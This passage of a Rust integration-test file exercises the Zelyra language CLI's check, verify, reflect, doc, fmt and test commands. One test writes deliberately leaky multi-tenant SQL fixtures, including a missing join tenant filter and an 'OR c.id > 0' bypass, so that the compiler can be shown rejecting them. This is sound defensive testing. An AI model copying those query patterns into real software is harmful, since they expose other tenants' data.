    assert_eq!(unknown.status.code(), Some(1));
    assert!(unknown.stderr.is_empty());
    let unknown_document: serde_json::Value = serde_json::from_slice(&unknown.stdout).unwrap();
    assert_eq!(unknown_document["success"], false);
    assert_eq!(unknown_document["diagnostics"][0]["code"], "E-IMPACT-001");
}

#[test]
fn invalid_format_is_rejected_without_machine_output_claims() {
    let output = run(&["check", "../examples/fibonacci.zyl", "--format=xml"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(output.stdout.is_empty());
    assert!(String::from_utf8_lossy(&output.stderr).contains("human` or `json"));
}

#[test]
fn typed_map_api_contract_drives_check_openapi_and_typescript() {
    let path = example("api_maps.zyl");
    let check = run(&["check", path.to_str().unwrap(), "--format=json"]);
    assert!(check.status.success());
    let check_document: serde_json::Value = serde_json::from_slice(&check.stdout).unwrap();
    assert_eq!(check_document["success"], true);

    let openapi = run(&["doc", path.to_str().unwrap(), "--openapi"]);
    assert!(openapi.status.success());
    let openapi_document: serde_json::Value = serde_json::from_slice(&openapi.stdout).unwrap();
    assert_eq!(
        openapi_document["paths"]["/settings"]["post"]["responses"]["200"]["content"]
            ["application/json"]["schema"]["additionalProperties"]["type"],
        "integer"
    );

    let typescript = run(&["doc", path.to_str().unwrap(), "--typescript"]);
    assert!(typescript.status.success());
    let client = String::from_utf8(typescript.stdout).unwrap();
    assert!(client.contains("Record<string, number>"));
}

#[test]
fn typed_view_bindings_are_checked_as_machine_diagnostics() {
    let valid = run(&[
        "check",
        example("typed_views.zyl").to_str().unwrap(),
        "--format=json",
    ]);
    assert!(valid.status.success());
    let valid_document: serde_json::Value = serde_json::from_slice(&valid.stdout).unwrap();
    assert_eq!(valid_document["success"], true);

    let invalid = run(&[
        "check",
        example("invalid_typed_views.zyl").to_str().unwrap(),
        "--format=json",
    ]);
    assert_eq!(invalid.status.code(), Some(1));
    let invalid_document: serde_json::Value = serde_json::from_slice(&invalid.stdout).unwrap();
    let codes = invalid_document["diagnostics"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|diagnostic| diagnostic["code"].as_str())
        .collect::<Vec<_>>();
    assert!(codes.contains(&"E-VIEW-010"));
    assert!(codes.contains(&"E-VIEW-015"));
}

#[test]
fn mir_and_runtime_diagnostics_report_imported_module_paths() {
    let directory = temporary_directory("multi-file-backend-diagnostics");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("helper.zyl"),
        "pub fn broken_tx() {\n    transaction {}\n}\n\npub fn divide_by_zero() -> Int {\n    return 10 / 0\n}\n",
    )
    .unwrap();
    fs::write(
        directory.join("main.zyl"),
        "import \"helper.zyl\" as helper\n\nfn main() {\n    print(helper::divide_by_zero())\n}\n",
    )
    .unwrap();

    for backend in ["mir", "bytecode"] {
        let output = run(&[
            "run",
            directory.join("main.zyl").to_str().unwrap(),
            "--backend",
            backend,
        ]);
        assert_eq!(output.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            stderr.contains("E-MIR-UNSUPPORTED-001"),
            "backend={backend} stderr={stderr}"
        );
        assert!(
            stderr.contains("helper.zyl:2:5"),
            "expected imported module path for backend={backend}, got stderr={stderr}"
        );
    }

    fs::write(
        directory.join("helper.zyl"),
        "pub fn divide_by_zero() -> Int {\n    return 10 / 0\n}\n",
    )
    .unwrap();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            directory.join("main.zyl").to_str().unwrap(),
            "--backend",
            backend,
        ]);
        assert_eq!(output.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            stderr.contains("E-RUNTIME-001"),
            "backend={backend} stderr={stderr}"
        );
        assert!(
            stderr.contains("helper.zyl:2:"),
            "expected imported module path for runtime error on backend={backend}, got stderr={stderr}"
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn table_state_machines_support_verify_reflect_docs_and_formatting() {
    let directory = temporary_directory("table-state-machines");
    fs::create_dir_all(&directory).unwrap();
    let file = directory.join("main.zyl");
    let source = r#"database main {
    engine: mariadb
}

table sales_orders {
    id: Id primary auto
    order_number: String(40) required unique
    status: String(24) default "draft"

    states status {
        draft -> confirmed, cancelled
        confirmed -> invoiced, cancelled
        invoiced -> paid
        paid -> final
        cancelled -> final
    }
}

fn main() {
}
"#;
    fs::write(&file, source).unwrap();

    let check = run(&["check", file.to_str().unwrap(), "--format=json"]);
    assert!(
        check.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&check.stderr)
    );

    let verify = run(&["verify", file.to_str().unwrap(), "--json"]);
    assert!(
        verify.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&verify.stdout),
        String::from_utf8_lossy(&verify.stderr)
    );
    let verify_doc: serde_json::Value = serde_json::from_slice(&verify.stdout).unwrap();
    assert!(
        verify_doc
            .as_array()
            .unwrap()
            .iter()
            .any(|item| item["kind"] == "state_machine" && item["status"] == "PROVEN"),
        "verify_doc: {verify_doc}"
    );

    let reflect = run(&["reflect", file.to_str().unwrap(), "--format=json"]);
    assert!(reflect.status.success());
    let reflect_doc: serde_json::Value = serde_json::from_slice(&reflect.stdout).unwrap();
    let machines = reflect_doc["tables"][0]["state_machines"]
        .as_array()
        .unwrap();
    assert_eq!(machines.len(), 1);
    assert_eq!(machines[0]["column"], "status");
    assert_eq!(machines[0]["initial"], "draft");

    let states_doc = run(&["doc", file.to_str().unwrap(), "--states"]);
    assert!(states_doc.status.success());
    let mermaid = String::from_utf8_lossy(&states_doc.stdout);
    assert!(mermaid.contains("stateDiagram-v2"));
    assert!(mermaid.contains("[*] --> draft"));
    assert!(mermaid.contains("draft --> confirmed"));
    assert!(mermaid.contains("paid --> [*]"));

    let openapi = run(&["doc", file.to_str().unwrap(), "--openapi"]);
    assert!(openapi.status.success());
    let openapi_doc: serde_json::Value = serde_json::from_slice(&openapi.stdout).unwrap();
    assert_eq!(
        openapi_doc["components"]["schemas"]["sales_orders"]["properties"]["status"]["enum"],
        serde_json::json!(["draft", "confirmed", "invoiced", "paid", "cancelled"])
    );

    let fmt_apply = run(&["fmt", file.to_str().unwrap()]);
    assert!(fmt_apply.status.success());
    let fmt_check = run(&["fmt", file.to_str().unwrap(), "--check"]);
    assert!(fmt_check.status.success());

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_standard_strict_templates_pass_check_and_allow_tests_subdir() {
    let invalid_dir = temporary_directory("new-strict-without-standard");
    let invalid = Command::new(binary())
        .args(["new", invalid_dir.to_str().unwrap(), "--strict"])
        .output()
        .unwrap();
    assert!(!invalid.status.success());
    assert!(
        String::from_utf8_lossy(&invalid.stderr).contains("--strict requires --layout standard"),
        "{}",
        String::from_utf8_lossy(&invalid.stderr)
    );

    for (label, extra_args, expects_domain_actions) in [
        ("minimal", vec![], false),
        ("mariadb-crud", vec!["--template", "mariadb-crud"], true),
        (
            "mariadb-business",
            vec!["--template", "mariadb-business"],
            true,
        ),
    ] {
        let directory = temporary_directory(&format!("new-standard-strict-{label}"));
        let mut args = vec![
            "new",
            directory.to_str().unwrap(),
            "--layout",
            "standard",
            "--strict",
        ];
        args.extend(extra_args);
        let created = Command::new(binary()).args(&args).output().unwrap();
        assert!(
            created.status.success(),
            "failed to create {label}: {}",
            String::from_utf8_lossy(&created.stderr)
        );
        let manifest = fs::read_to_string(directory.join("zelyra.toml")).unwrap();
        assert!(manifest.contains("layout = \"standard\""));
        assert!(manifest.contains("strict_architecture = true"));
        assert_eq!(
            directory.join("domain/actions.zyl").is_file(),
            expects_domain_actions,
            "unexpected domain/actions.zyl state for {label}"
        );

        // Verify `tests/*.zyl` modules are accepted under strict_architecture = true.
        fs::create_dir_all(directory.join("tests")).unwrap();
        fs::write(
            directory.join("tests/smoke.zyl"),
            "pub fn ok() -> Bool { return true }\n",
        )
        .unwrap();
        let entry = directory.join("main.zyl");
        let original_main = fs::read_to_string(&entry).unwrap();
        fs::write(
            &entry,
            format!("import \"tests/smoke.zyl\" as smoke\n{original_main}"),
        )
        .unwrap();

        let checked = Command::new(binary())
            .args(["check", entry.to_str().unwrap()])
            .output()
            .unwrap();
        assert!(
            checked.status.success(),
            "strict check failed for {label}: {}",
            String::from_utf8_lossy(&checked.stderr)
        );
        fs::remove_dir_all(directory).unwrap();
    }
}

#[test]
fn standalone_form_typed_execute_checks_capabilities_architecture_and_rejects_guards() {
    let directory = temporary_directory("standalone-form-execute");
    for subdir in ["schema", "domain", "routes", "assets", "public"] {
        fs::create_dir_all(directory.join(subdir)).unwrap();
    }
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"form-exec\"\nlayout = \"standard\"\nstrict_architecture = true\n\n[capabilities]\ndatabase = true\n",
    )
    .unwrap();
    fs::write(
        directory.join("schema/tables.zyl"),
        "database main { engine: mariadb }\n\ntable customers {\n    id: Id primary auto\n    name: String(100) required\n    access {\n        read_write: [\"domain/actions.zyl\", \"routes/web.zyl\"]\n    }\n}\n",
    )
    .unwrap();
    fs::write(
        directory.join("domain/actions.zyl"),
        "import \"schema::tables\" as schema\n\npub fn create_customer(name: String) uses Database(write) {\n    sql { INSERT INTO customers (name) VALUES (:name) }\n}\n",
    )
    .unwrap();
    fs::write(
        directory.join("main.zyl"),
        "import \"routes::web\" as web\nimport \"schema::tables\" as schema\n\nfn main() {}\n",
    )
    .unwrap();

    // Positive: standalone form delegates write to domain module via typed execute block.
    fs::write(
        directory.join("routes/web.zyl"),
        "import \"schema::tables\" as schema\nimport \"domain::actions\" as actions\n\nform CustomerQuickCreate -> customers {\n    fields { name }\n    action save {\n        uses Database(write)\n        execute {\n            actions::create_customer(name)\n        }\n        redirect \"/customers\"\n    }\n}\n",
    )
    .unwrap();
    let entry = directory.join("main.zyl");
    let ok = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        ok.status.success(),
        "{}",
        String::from_utf8_lossy(&ok.stderr)
    );

    // Negative 1: missing `uses Database(write)` on standalone form execute fails with E-CAP-001.
    fs::write(
        directory.join("routes/web.zyl"),
        "import \"schema::tables\" as schema\nimport \"domain::actions\" as actions\n\nform CustomerQuickCreate -> customers {\n    fields { name }\n    action save {\n        execute {\n            actions::create_customer(name)\n        }\n        redirect \"/customers\"\n    }\n}\n",
    )
    .unwrap();
    let missing_cap = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!missing_cap.status.success());
    assert!(
        String::from_utf8_lossy(&missing_cap.stderr).contains("E-CAP-001"),
        "{}",
        String::from_utf8_lossy(&missing_cap.stderr)
    );

    // Negative 2: direct write SQL inside route form execute is rejected by strict_architecture.
    fs::write(
        directory.join("routes/web.zyl"),
        "import \"schema::tables\" as schema\n\nform CustomerQuickCreate -> customers {\n    fields { name }\n    action save {\n        uses Database(write)\n        execute {\n            sql { INSERT INTO customers (name) VALUES (:name) }\n        }\n        redirect \"/customers\"\n    }\n}\n",
    )
    .unwrap();
    let direct_write = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!direct_write.status.success());
    assert!(
        String::from_utf8_lossy(&direct_write.stderr).contains("E-ARCH-002"),
        "{}",
        String::from_utf8_lossy(&direct_write.stderr)
    );

    // Negative 3: `guard` remains rejected on standalone forms with E-FORM-002.
    fs::write(
        directory.join("routes/web.zyl"),
        "import \"schema::tables\" as schema\nimport \"domain::actions\" as actions\n\nform CustomerQuickCreate -> customers {\n    fields { name }\n    action save {\n        guard when name == \"\" { error: \"name required\" }\n        uses Database(write)\n        execute {\n            actions::create_customer(name)\n        }\n        redirect \"/customers\"\n    }\n}\n",
    )
    .unwrap();
    let guard_err = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!guard_err.status.success());
    assert!(
        String::from_utf8_lossy(&guard_err.stderr).contains("E-FORM-002"),
        "{}",
        String::from_utf8_lossy(&guard_err.stderr)
    );

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn guarded_state_machines_support_verify_reflect_mermaid_and_reject_impure_or_non_bool_guards() {
    let directory = temporary_directory("guarded-state-machines");
    fs::create_dir_all(&directory).unwrap();
    let file = directory.join("main.zyl");
    fs::write(
        &file,
        r#"
database main { engine: mariadb }

table sales_orders {
    id: Id primary auto
    total_amount: Decimal(12, 2) required
    status: String(24) default "draft"

    states status {
        draft -> confirmed when total_amount > decimal("0") : "Order total must be positive."
        draft -> cancelled
        confirmed -> paid
        paid -> final
        cancelled -> final
    }
}

fn main() {}
"#,
    )
    .unwrap();
    let run = |args: &[&str]| Command::new(binary()).args(args).output().unwrap();

    let checked = run(&["check", file.to_str().unwrap()]);
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );

    let verified = run(&["verify", file.to_str().unwrap(), "--json"]);
    assert!(verified.status.success());
    let verify_doc: serde_json::Value = serde_json::from_slice(&verified.stdout).unwrap();
    let entry = verify_doc
        .as_array()
        .unwrap()
        .iter()
        .find(|item| item["kind"] == "state_machine")
        .unwrap();
    assert_eq!(entry["status"], "PROVEN");
    assert!(
        entry["message"]
            .as_str()
            .unwrap()
            .contains("1 guarded transition(s) enforced at runtime"),
        "{}",
        entry["message"]
    );

    let mermaid = run(&["doc", file.to_str().unwrap(), "--states"]);
    assert!(mermaid.status.success());
    let mermaid_text = String::from_utf8_lossy(&mermaid.stdout);
    assert!(
        mermaid_text.contains("draft --> confirmed : [guarded] Order total must be positive."),
        "{mermaid_text}"
    );

    let reflect = run(&["reflect", file.to_str().unwrap(), "--format=json"]);
    assert!(reflect.status.success());
    let reflect_doc: serde_json::Value = serde_json::from_slice(&reflect.stdout).unwrap();
    let transitions = reflect_doc["tables"][0]["state_machines"][0]["transitions"]
        .as_array()
        .unwrap();
    assert_eq!(transitions[0]["guarded"], true);
    assert_eq!(transitions[1]["guarded"], false);

    // Negative: non-Bool guard expression is rejected by the type checker.
    let bad_file = directory.join("bad_guard.zyl");
    fs::write(
        &bad_file,
        r#"
database main { engine: mariadb }

table sales_orders {
    id: Id primary auto
    total_amount: Int required
    status: String(24) default "draft"

    states status {
        draft -> confirmed when total_amount : "Must be Bool."
        confirmed -> final
    }
}

fn main() {}
"#,
    )
    .unwrap();
    let bad_check = run(&["check", bad_file.to_str().unwrap()]);
    assert!(!bad_check.status.success());
    assert!(
        String::from_utf8_lossy(&bad_check.stderr).contains("E-TYPE-001"),
        "{}",
        String::from_utf8_lossy(&bad_check.stderr)
    );

    // Negative: impure (Clock) guard expression is rejected by capability checking.
    let impure_file = directory.join("impure_guard.zyl");
    fs::write(
        &impure_file,
        r#"
database main { engine: mariadb }

table sales_orders {
    id: Id primary auto
    status: String(24) default "draft"

    states status {
        draft -> confirmed when now() == now() : "Impure guard."
        confirmed -> final
    }
}

fn main() {}
"#,
    )
    .unwrap();
    let impure_check = run(&["check", impure_file.to_str().unwrap()]);
    assert!(!impure_check.status.success());
    assert!(
        String::from_utf8_lossy(&impure_check.stderr).contains("E-CAP-001"),
        "{}",
        String::from_utf8_lossy(&impure_check.stderr)
    );

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn compiler_verifies_multi_table_tenant_scoped_select_queries_and_rejects_leaks() {
    let directory = temporary_directory("tenant-multi-table-select");
    fs::create_dir_all(&directory).unwrap();
    let run = |args: &[&str]| Command::new(binary()).args(args).output().unwrap();

    let base_schema = r#"
database main { engine: mariadb }

type TenantId = Id

table customers scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
    email: Email required
}

table unsubscriptions scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
    customer_id: Id required references customers
}
"#;

    // Positive: verified multi-table LEFT JOIN exclusion query with nominal TenantId.
    let valid_file = directory.join("valid.zyl");
    fs::write(
        &valid_file,
        format!(
            r#"{base_schema}
fn campaign_recipients(tenant_id: TenantId) -> Customer[] uses Database(read) {{
    return sql<Customer[]> {{
        SELECT c.id, c.tenant_id, c.email
        FROM customers c
        LEFT JOIN unsubscriptions u
            ON u.customer_id = c.id AND u.tenant_id = :tenant_id
        WHERE c.tenant_id = :tenant_id
          AND u.id IS NULL
    }}
}}

fn main() {{}}
"#
        ),
    )
    .unwrap();
    let ok = run(&["check", valid_file.to_str().unwrap()]);
    assert!(
        ok.status.success(),
        "verified multi-table tenant query should pass: {}",
        String::from_utf8_lossy(&ok.stderr)
    );

    // Negative 1: missing tenant filter on LEFT JOIN table fails with E-TENANT-003.
    let leak_join = directory.join("leak_join.zyl");
    fs::write(
        &leak_join,
        format!(
            r#"{base_schema}
fn leaky_recipients(tenant_id: TenantId) -> Customer[] uses Database(read) {{
    return sql<Customer[]> {{
        SELECT c.id, c.tenant_id, c.email
        FROM customers c
        LEFT JOIN unsubscriptions u ON u.customer_id = c.id
        WHERE c.tenant_id = :tenant_id AND u.id IS NULL
    }}
}}

fn main() {{}}
"#
        ),
    )
    .unwrap();
    let leak_res = run(&["check", leak_join.to_str().unwrap()]);
    assert!(!leak_res.status.success());
    assert!(
        String::from_utf8_lossy(&leak_res.stderr).contains("E-TENANT-003"),
        "{}",
        String::from_utf8_lossy(&leak_res.stderr)
    );

    // Negative 2: top-level OR bypass fails with E-TENANT-003.
    let or_bypass = directory.join("or_bypass.zyl");
    fs::write(
        &or_bypass,
        format!(
            r#"{base_schema}
fn bypass(tenant_id: TenantId) -> Customer[] uses Database(read) {{
    return sql<Customer[]> {{
        SELECT c.id, c.tenant_id, c.email
        FROM customers c
        WHERE c.tenant_id = :tenant_id OR c.id > 0
    }}
}}

fn main() {{}}
"#
        ),
    )
    .unwrap();
    let or_res = run(&["check", or_bypass.to_str().unwrap()]);
    assert!(!or_res.status.success());
    assert!(
        String::from_utf8_lossy(&or_res.stderr).contains("E-TENANT-003"),
        "{}",
        String::from_utf8_lossy(&or_res.stderr)
    );

    // Negative 3: raw Int instead of nominal TenantId fails with E-TENANT-003.
    let raw_int = directory.join("raw_int.zyl");
    fs::write(
        &raw_int,
        format!(
            r#"{base_schema}
fn untyped(tenant_id: Int) -> Customer[] uses Database(read) {{
    return sql<Customer[]> {{
        SELECT c.id, c.tenant_id, c.email
        FROM customers c
        WHERE c.tenant_id = :tenant_id
    }}
}}

fn main() {{}}
"#
        ),
    )
    .unwrap();
    let raw_res = run(&["check", raw_int.to_str().unwrap()]);
    assert!(!raw_res.status.success());
    assert!(
        String::from_utf8_lossy(&raw_res.stderr).contains("E-TENANT-003"),
        "{}",
        String::from_utf8_lossy(&raw_res.stderr)
    );

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn zelyra_test_runner_supports_declarative_tests_filter_json_and_failures() {
    let directory = temporary_directory("zelyra-test-runner");
    let tests_dir = directory.join("tests");
    fs::create_dir_all(&tests_dir).unwrap();

    let passing_file = tests_dir.join("invoice_test.zyl");
    fs::write(
        &passing_file,
        r#"
fn identity<T>(value: T) -> T {
    return value
}

fn divide(a: Int, b: Int) -> Result<Int, String> {
    if b == 0 {
        return Err("division by zero")
    }
    return Ok(a / b)
}

test "calculates totals with generics and interpolation" {
    net = identity<Int>(100)
    tax = 19
    total = net + tax
    summary = "Total: {total} EUR"
    assert_eq(total, 119)
    assert_ne(total, 100)
    assert_eq(summary, "Total: 119 EUR")
}

test "asserts Result ok and err variants" {
    quotient = assert_ok(divide(20, 4))
    assert_eq(quotient, 5)
    message = assert_err(divide(20, 0))
    assert_eq(message, "division by zero")
}
"#,
    )
    .unwrap();

    // 1. Directory discovery + human output
    let human = run(&["test", directory.to_str().unwrap()]);
    assert!(
        human.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&human.stdout),
        String::from_utf8_lossy(&human.stderr)
    );
    let human_out = String::from_utf8_lossy(&human.stdout);
    assert!(
        human_out.contains("PASS calculates totals with generics and interpolation"),
        "{human_out}"
    );
    assert!(
        human_out.contains("PASS asserts Result ok and err variants"),
        "{human_out}"
    );
    assert!(human_out.contains("2 passed; 0 failed"), "{human_out}");

    // 2. --filter + --format json
    let filtered = run(&[
        "test",
        directory.to_str().unwrap(),
        "--filter",
        "Result",
        "--format",
        "json",
    ]);
    assert!(
        filtered.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&filtered.stderr)
    );
    let json_val: serde_json::Value =
        serde_json::from_slice(&filtered.stdout).expect("valid JSON output");
    assert_eq!(json_val["schema_version"], "1");
    assert_eq!(json_val["status"], "passed");
    assert_eq!(json_val["summary"]["total"], 1);
    assert_eq!(json_val["summary"]["passed"], 1);
    assert_eq!(json_val["summary"]["failed"], 0);
    assert_eq!(json_val["summary"]["filtered_out"], 1);
    assert_eq!(
        json_val["tests"][0]["name"],
        "asserts Result ok and err variants"
    );
    assert_eq!(json_val["tests"][0]["status"], "passed");

    // 3. Failing test returns exit code 1 with diagnostic
    let failing_file = directory.join("failing.zyl");
    fs::write(
        &failing_file,
        r#"
test "fails with clear diff" {
    assert_eq(1 + 1, 3)
}
"#,
    )
    .unwrap();
    let failed = run(&["test", failing_file.to_str().unwrap(), "--format", "json"]);
    assert_eq!(failed.status.code(), Some(1));
    let fail_json: serde_json::Value =
        serde_json::from_slice(&failed.stdout).expect("valid JSON failure output");
    assert_eq!(fail_json["status"], "failed");
    assert_eq!(fail_json["summary"]["failed"], 1);
    assert!(
        fail_json["tests"][0]["error"]
            .as_str()
            .unwrap_or("")
            .contains("expected `2` == `3`"),
        "{fail_json}"
    );

    // 4. Capability discipline holds inside test blocks
    let cap_fail_file = directory.join("cap_fail.zyl");
    fs::write(
        &cap_fail_file,
        r#"
test "undeclared filesystem read is rejected" {
    content = read_text("README.md")
    assert_ne(content, "")
}
"#,
    )
    .unwrap();
    let cap_fail = run(&["test", cap_fail_file.to_str().unwrap()]);
    assert!(!cap_fail.status.success());
    assert!(
        String::from_utf8_lossy(&cap_fail.stderr).contains("capability check failed"),
        "{}",
        String::from_utf8_lossy(&cap_fail.stderr)
    );

    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
#[test]
fn optional_smt_verification_is_bounded_and_never_upgrades_solver_output_to_proven() {
    let source = r#"
fn supported(amount: Int) requires { amount > 0 } { }
fn unsupported(x: String) requires { x == "ok" } { }
fn main() { }
"#;
    let (directory, path) = temporary_project_source("optional-smt", source);
    let marker = directory.join("solver-was-run");
    let _unused_solver = temporary_solver(
        &directory,
        "unused-solver",
        &format!(
            "touch {}\ncat >/dev/null\nprintf 'sat\\n'",
            marker.display()
        ),
    );

    let without_solver = run(&["verify", path.to_str().unwrap(), "--json"]);
    assert!(
        without_solver.status.success(),
        "{}",
        String::from_utf8_lossy(&without_solver.stderr)
    );
    let legacy_json: serde_json::Value = serde_json::from_slice(&without_solver.stdout).unwrap();
    assert!(legacy_json.is_array());
    assert!(
        !marker.exists(),
        "solver must not start unless explicitly selected"
    );

    let sat_solver = temporary_solver(&directory, "sat-solver", "cat >/dev/null\nprintf 'sat\\n'");
    let sat = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            sat_solver.to_str().unwrap(),
            "--smt-solver-version",
            "test-1",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        sat.status.success(),
        "{}",
        String::from_utf8_lossy(&sat.stderr)
    );
    let sat_json: serde_json::Value = serde_json::from_slice(&sat.stdout).unwrap();
    assert_eq!(sat_json["schema_version"], 1);
    let reports = sat_json["smt_preconditions"].as_array().unwrap();
    let supported = reports
        .iter()
        .find(|report| report["function"] == "supported")
        .unwrap();
    assert_eq!(supported["status"], "SAT");
    assert_eq!(supported["evidence_class"], "ASSUMED");
    assert_eq!(supported["solver"]["version"], "test-1");
    assert!(supported["trust_assumption"]
        .as_str()
        .unwrap()
        .contains("not independently proof-checked"));
    let unsupported = reports
        .iter()
        .find(|report| report["function"] == "unsupported")
        .unwrap();
    assert_eq!(unsupported["status"], "UNSUPPORTED");
    assert_eq!(unsupported["evidence_class"], "UNVERIFIED");

    let unsat_solver = temporary_solver(
        &directory,
        "unsat-solver",
        "cat >/dev/null\nprintf 'unsat\\n'",
    );
    let unsat = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            unsat_solver.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    let unsat_json: serde_json::Value = serde_json::from_slice(&unsat.stdout).unwrap();
    assert_eq!(unsat_json["smt_preconditions"][0]["status"], "UNSAT");
    assert_eq!(
        unsat_json["smt_preconditions"][0]["evidence_class"],
        "ASSUMED"
    );

    let unknown_solver = temporary_solver(
        &directory,
        "unknown-solver",
        "cat >/dev/null\nprintf 'unknown\\n'",
    );
    let unknown = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            unknown_solver.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    let unknown_json: serde_json::Value = serde_json::from_slice(&unknown.stdout).unwrap();
    assert_eq!(unknown_json["smt_preconditions"][0]["status"], "UNKNOWN");
    assert_eq!(
        unknown_json["smt_preconditions"][0]["evidence_class"],
        "UNVERIFIED"
    );

    let timeout_solver = temporary_solver(&directory, "timeout-solver", "exec sleep 1");
    let timeout = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            timeout_solver.to_str().unwrap(),
            "--smt-timeout-ms",
            "25",
            "--json",
        ])
        .output()
        .unwrap();
    let timeout_json: serde_json::Value = serde_json::from_slice(&timeout.stdout).unwrap();
    assert_eq!(timeout_json["smt_preconditions"][0]["status"], "TIMEOUT");
    assert_eq!(
        timeout_json["smt_preconditions"][0]["evidence_class"],
        "UNVERIFIED"
    );

    let malformed_solver = temporary_solver(
        &directory,
        "malformed-solver",
        "cat >/dev/null\nprintf 'sat\\nextra\\n'",
    );
    let malformed = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            malformed_solver.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    let malformed_json: serde_json::Value = serde_json::from_slice(&malformed.stdout).unwrap();
    assert_eq!(
        malformed_json["smt_preconditions"][0]["status"],
        "MALFORMED_RESPONSE"
    );
    assert_eq!(
        malformed_json["smt_preconditions"][0]["evidence_class"],
        "UNVERIFIED"
    );

    let oversized_solver = temporary_solver(
        &directory,
        "oversized-solver",
        "cat >/dev/null\ndd if=/dev/zero bs=70000 count=1 2>/dev/null",
    );
    let oversized = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            oversized_solver.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    let oversized_json: serde_json::Value = serde_json::from_slice(&oversized.stdout).unwrap();
    assert_eq!(
        oversized_json["smt_preconditions"][0]["status"],
        "MALFORMED_RESPONSE"
    );
    assert_eq!(
        oversized_json["smt_preconditions"][0]["evidence_class"],
        "UNVERIFIED"
    );
    assert!(oversized_json["smt_preconditions"][0]["message"]
        .as_str()
        .unwrap()
        .contains("64 KiB"));

    let failing_solver = temporary_solver(&directory, "failing-solver", "cat >/dev/null\nexit 2");
    let failing = Command::new(binary())
        .args([
            "verify",
            path.to_str().unwrap(),
            "--smt-solver",
            failing_solver.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    let failing_json: serde_json::Value = serde_json::from_slice(&failing.stdout).unwrap();
    assert_eq!(
        failing_json["smt_preconditions"][0]["status"],
        "SOLVER_ERROR"
    );
    assert_eq!(
        failing_json["smt_preconditions"][0]["evidence_class"],
        "UNVERIFIED"
    );

    let invalid_timeout = run(&[
        "verify",
        path.to_str().unwrap(),
        "--smt-solver",
        sat_solver.to_str().unwrap(),
        "--smt-timeout-ms",
        "0",
    ]);
    assert_eq!(invalid_timeout.status.code(), Some(2));

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn states_v2_four_eyes_and_workflows_verify_reflect_doc_and_reject_invalid_cases() {
    let directory = temporary_directory("zelyra-150-workflows");
    fs::create_dir_all(&directory).unwrap();
    let valid_file = directory.join("main.zyl");
    fs::write(
        &valid_file,
        r#"
table purchase_orders {
    id: Id primary auto
    created_by: Id required
    total_amount: Decimal(12, 2) required
    status: String(24) default "draft"

    states status {
        draft -> submitted
        submitted -> approved requires role("approver"), four_eyes(created_by) when total_amount > decimal("0") : "Amount must be positive."
        submitted -> rejected requires role("approver")
        approved -> final
        rejected -> final
    }
}

fn escalate_order() {
    print("escalated")
}

fn notify_approved() {
    print("approved")
}

fn release_budget() {
    print("released")
}

workflow PurchaseApproval on purchase_orders.status {
    after 72h in submitted -> escalate_order
    on enter approved {
        notify_approved()
    }
    compensate on rejected {
        release_budget()
    }
}

fn main() {}
"#,
    )
    .unwrap();

    // 1. zelyra check passes
    let check_res = run(&["check", valid_file.to_str().unwrap()]);
    assert!(
        check_res.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&check_res.stderr)
    );

    // 2. zelyra verify --json proves both state machine and workflow
    let verify_res = run(&["verify", valid_file.to_str().unwrap(), "--json"]);
    assert!(
        verify_res.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&verify_res.stderr)
    );
    let verify_json: serde_json::Value =
        serde_json::from_slice(&verify_res.stdout).expect("valid verify JSON");
    let results = verify_json.as_array().unwrap();
    assert!(
        results
            .iter()
            .any(|item| item["kind"] == "workflow" && item["status"] == "PROVEN"),
        "{verify_json}"
    );

    // 3. zelyra reflect --format=json exports required_roles, four_eyes_column, and workflows
    let reflect_res = run(&["reflect", valid_file.to_str().unwrap(), "--format=json"]);
    assert!(
        reflect_res.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&reflect_res.stderr)
    );
    let reflect_json: serde_json::Value =
        serde_json::from_slice(&reflect_res.stdout).expect("valid reflect JSON");
    let transitions = reflect_json["tables"][0]["state_machines"][0]["transitions"]
        .as_array()
        .unwrap();
    assert!(
